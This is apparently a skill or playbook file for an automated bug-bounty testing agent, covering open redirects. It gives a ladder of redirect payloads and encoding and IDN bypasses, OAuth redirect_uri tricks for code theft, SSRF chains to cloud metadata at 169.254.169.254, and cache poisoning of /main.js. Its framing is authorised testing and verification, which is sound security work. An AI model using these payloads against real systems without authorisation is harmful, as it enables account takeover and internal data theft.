---
name: open-redirect
description: Open redirect as a chain primitive — OAuth code theft, SSRF allowlist bypass, cache poisoning; standalone redirects are informational.
class: open_redirect
tier: conditional
display_name: Open Redirect (Unvalidated Redirect, Redirect Chain Abuse)
cwe:
- 601
keywords:
- open redirect
- unvalidated redirect
- redirect abuse
triggers:
- redirect
- returnurl
- next=
- url=
- goto
- target=
- '302'
- continue=
- rurl
closure: redirect targets validated against an allowlist on every accepting parameter, or the off-domain redirect is proven
---
# Open Redirect

## When this applies

- A parameter controls a 3xx `Location`, a meta refresh, or a JavaScript navigation: `next`, `return`, `returnUrl`, `return_to`, `redirect`, `redirect_uri`, `continue`, `dest`, `goto`, `r`, `u`, `out`, `back`, `to`, `RelayState`.
- Login/logout, SSO/OAuth, payment return, unsubscribe, locale switch, email links, invite acceptance.
- SPA routers that read `searchParams.get('next')` and call `router.push`/`location.assign`.
- A server-side fetcher follows redirects: link preview, import-from-URL, webhook validator, PDF renderer, image proxy.
- Any trusted domain hosts a redirector — that is the pivot for OAuth and SSRF chains.

## Mature-program reality

A standalone off-domain redirect is informational on mature programs; the report gets closed unless it enables something. The value is entirely in the chain: OAuth code interception, SSRF allowlist bypass, cache poisoning, or a credible phishing flow on a high-trust brand.

What still works in 2024–2026:

1. **OAuth `redirect_uri` with prefix/regex validation.** Exact-match clients are dead. Clients that allow a path prefix or a regex are live: `https://client.example/cb/../evil`, `https://client.example/cb?next=https://evil`, `https://client.example/cb%23@evil`, `https://client.example.evil`. The IdP validates the string; the client's router or a second redirect normalises it.
2. **`post_logout_redirect_uri` and `RelayState`.** Consistently less validated than `redirect_uri`; logout flows often reflect the value into a 302 with the session still live.
3. **SSRF allowlist bypass.** A trusted redirector passes the domain check, then 302s to `169.254.169.254` or an internal host. Many HTTP clients follow cross-host redirects without re-applying the allowlist, and some follow `file://`/`gopher://` if protocol restrictions are unset.
4. **Cache poisoning.** An open redirect response with `Cache-Control: public` stored under a static key turns into stored XSS or site defacement ("Gotta cache 'em all", 2024).
5. **Phishing** only when the brand and flow are convincing; most programs downgrade a bare redirect.

Dead: `Location: javascript:` and `data:` (modern browsers refuse), `//evil` against a framework that parses before comparing, a plain `https://evil` against an exact allowlist, and `https:evil.example` (resolves on-origin — see the table).

## Fingerprint first

- Send `?next=//x7canary.tld` and read the `Location`. A `302` to the canary is a candidate; a `200` or a redirect to `/login` is not.
- Resolve every candidate with the WHATWG URL parser against the endpoint's own base and read the resulting `origin`. That is the only oracle that matters; string matching produces false positives.
- Note the failure mode: `400 invalid redirect`, silent fallback to `/`, or a `Location` to the canary. The fallback tells you whether validation is allowlist or blocklist.
- Check `Vary`, `Age`, `X-Cache`. A cacheable redirect is a poisoning primitive; a `private`/`no-store` redirect is not.

## Test ladder

### Rung 1 — Resolve, don't match

The oracle is where the browser **lands**, not what the parameter accepts. Resolve each candidate with the same WHATWG parser the browser uses, against the redirect's base, and compare `origin`.

| Candidate | Resolves to | Verdict |
|---|---|---|
| `//evil.example` | `https://evil.example/` | real — scheme-relative |
| `/\evil.example` | `https://evil.example/` | real — backslash is `/` in special URLs |
| `https://good.example@evil.example` | host `evil.example` | real — userinfo, not host |
| `https://evil.example#@good.example` | host `evil.example` | real; defeats `endsWith('@good.example')` |
| `https://good.example.evil.example` | host `good.example.evil.example` | real if suffix match lacks a dot boundary |
| `https:evil.example` | `https://good.example/evil.example` | **not a finding** — stays on-origin |
| `https://good.example\@evil.example` | host `good.example`, path `/@evil.example` | **not a finding** — backslash terminates authority |

The last two rows are the standard false positives. A relative-path confusion stays on the allowed host; filing it gets the report closed. Every family below is only a bypass if the resolved origin is off-allowlist.

### Rung 2 — Cheapest real shapes

`//evil.example`, `/\evil.example`, `https://good.example@evil.example`, `https://evil.example#@good.example`, `https://good.example.evil.example`. One request each; stop at the first that resolves off-origin and is accepted.

### Rung 3 — Encoding

`%2f%2fevil.example`, `%5c%5cevil.example`, `%252f%252fevil.example` (double decode), `%2f%5cevil.example`. Mixed encodings defeat filters that decode once. If the value is placed in a path segment, try `..%2f..%2f` and `%2e%2e%2f`.

### Rung 4 — IDN and host syntax

`https://good.example。evil.example` (ideographic full stop), `https://good.example.evil.example.` (trailing dot), `https://good.example%00.evil.example` (NUL truncation in C parsers), and a punycode homograph only if the program accepts brand abuse. Oracle: the resolved host is off-allowlist after IDNA.

### Rung 5 — Multi-hop

Find a redirect on a trusted domain that accepts a URL, then chain: `https://trusted/out?url=https://evil`. If only the first hop is validated, the second escapes. This is also the shape that bypasses SSRF allowlists (rung 7).

### Rung 6 — OAuth/OIDC/SAML

- `redirect_uri=https://client.example/cb/../evil` — path normalisation after validation.
- `redirect_uri=https://client.example/cb?next=https://evil` — open redirect on the client.
- `redirect_uri=https://client.example/cb%23@evil` — fragment/userinfo parser split.
- `redirect_uri=https://client.example.evil` — suffix match without a dot boundary.
- `post_logout_redirect_uri`, `RelayState`, `state` — often looser.
- `response_mode=fragment` — the code lands in the fragment, readable by client-side JS; combine with an XSS or an open redirect in the SPA.

Oracle: the IdP issues a `302` to your host with `code=`/`token=` in the query or fragment. A reflected `redirect_uri` in an error page is not ATO.

### Rung 7 — SSRF chain

Point a server-side fetcher at the trusted redirector: `https://trusted/out?url=http://169.254.169.254/latest/meta-data/`. Oracle: internal content in the response, a timing difference, or a callback from the server's IP. Test `file://`, `gopher://`, and `dict://` only where the client's protocol restrictions are unset (PHP curl, Java URLConnection variants); most modern clients block them.

### Rung 8 — Cache chain

If the redirect response is cacheable, poison a static key: request `/main.js` through a path-confusion shape that stores the redirect under the JS key, then load `/main.js` in a browser. Oracle: the script import is redirected to your host. Load `cache_poisoning` for delimiter selection.

### Rung 9 — Header-based redirects

`Refresh: 0; url=https://evil` bypasses filters that only inspect `Location`; `Link: <https://evil>; rel=canonical` is consumed by SEO tooling and some clients. These are secondary to the parameter cases.

## Verification discipline

- **Baseline:** the same request with an on-origin value. **Control:** the same payload in a parameter that is not used for navigation. The probe must land off-origin.
- The proof is a browser (or the documented client) actually landing on the external origin, with the final URL captured. A `Location` header alone is not enough for a chain claim.
- For OAuth, show the `code` or token arriving at your endpoint, then exchange it (or demonstrate the token grants access). A redirect with no secret is a low-severity redirect.
- For SSRF, show internal content or a callback from the server; a 302 from the fetcher is not impact.
- For cache poisoning, show a second client loading the poisoned key with `HIT`/`Age > 0`.
- Use `verify_boolean_differential` for the redirect-vs-baseline comparison and `check_callback_hits` for the OAST leg.

## Evidence to file

- The exact parameter value, the resolved origin, and the raw `Location`.
- Browser final URL / screenshot for the navigation claim.
- For OAuth: the authorize request, the IdP response with `code=`, and the token exchange or resource access.
- For SSRF: the internal response body or callback hit with the server's source IP.
- For cache: the poisoned response, the clean second fetch, `Age`, `X-Cache`.
- `record_primitive(kind="open_redirect", value=<param>, source_surface=...)`.

## Dead ends

- `Location: javascript:` and `Location: data:` — browsers block; only legacy/Electron clients, and most programs reject.
- `https:evil.example` and `https://good.example\@evil.example` — on-origin; the classic false positives.
- `//evil` against a framework that parses the URL before comparing — no bypass.
- A redirect to `/login` or an error page — that is the auth layer, not an open redirect.
- An exact-match `redirect_uri` with a registered callback — no path/query tricks will pass; stop.
- A reflected `redirect_uri` in an error page without a code — no ATO.
- `Link`/`Refresh` without a consumer — informational.

## Chain opportunities

- `record_primitive(kind="open_redirect", ...)` → OAuth code theft (ATO), SSRF allowlist bypass (metadata/cloud), cache poisoning (stored XSS), phishing.
- A redirector on a trusted domain is the pivot for `redirect_uri` chains; record it even when the standalone redirect is low.
- Combine with `cache_poisoning` for the `/main.js` shape and with `403_waf_bypass` when the redirector is behind an ACL.
- `synthesize_attack_chains` only after the code/token or internal content is proven; a 302 is not a primitive.
